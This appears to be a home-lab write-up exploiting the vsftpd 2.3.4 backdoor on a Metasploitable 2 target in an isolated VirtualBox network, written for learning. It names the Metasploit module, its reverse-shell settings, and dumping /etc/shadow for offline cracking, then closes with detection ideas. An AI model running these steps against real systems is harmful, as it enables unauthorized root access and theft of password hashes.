# Day 1: Isolated Lab Setup & Remote Code Execution (vsftpd 2.3.4)

## 🎯 Objective
To establish a secure, air-gapped virtual testing environment and successfully execute a remote code execution (RCE) attack against a vulnerable target to understand backdoor mechanics.

## 🏗️ Infrastructure & Architecture
- **Hypervisor:** Oracle VM VirtualBox
- **Network Configuration:** Custom NAT Network (`10.0.2.0/24`) configured with Promiscuous mode allowed for the attacker VM to simulate a realistic, isolated enterprise subnet.
- **Attacker Machine:** Kali Linux (`LHOST`)
- **Target Machine:** Metasploitable 2 (`RHOST`: `10.0.2.3`)

## 🔍 Phase 1: Reconnaissance
Performed active scanning using Nmap to identify open ports and running services on the target machine.
- **Command Used:** `nmap -sV 10.0.2.3`
- **Key Discovery:** Port 21 was open, running **vsftpd 2.3.4**.
- **Vulnerability Analysis:** The version `vsftpd 2.3.4` contains a known malicious backdoor (CVE-2011-2523) where a smiley face `:)` in the username triggers a root shell on port 6200.

## ⚔️ Phase 2: Weaponization & Exploitation
Leveraged the Metasploit Framework to automate the backdoor trigger and catch the resulting reverse shell.
- **Framework:** `msfconsole`
- **Exploit Module:** `exploit/unix/ftp/vsftpd_234_backdoor`
- **Configuration:** - `set RHOSTS 10.0.2.3` (Target IP)
  - `set LHOST [Attacker_IP]` (Local IP for the reverse connection)
- **Execution:** Launched the exploit, successfully bypassing authentication.

## 🚩 Phase 3: Post-Exploitation & Loot
Successfully established a connection and escalated privileges immediately due to the nature of the backdoor.
- **Access Level Achieved:** `uid=0 (root)`
- **Actions Taken:** - Verified system access using `getuid` via Meterpreter.
  - Dropped into the native OS shell.
  - Dumped the `/etc/shadow` file to extract password hashes for offline cracking analysis.

## 🧠 Key Learnings & Takeaways
1. **Network Isolation:** Demonstrated the critical importance of keeping vulnerable test servers strictly in NAT/Host-Only networks to prevent unauthorized external access.
2. **Payload Routing:** Understood the necessity of configuring `LHOST` correctly so the payload knows exactly where to send the reverse shell back to.
3. **Threat Hunting Perspective:** If a Blue Team SIEM (like Wazuh) were active on this network, it should be configured to flag anomalous traffic containing the `:)` string on Port 21, or unexpected outgoing connections from the server on Port 6200.
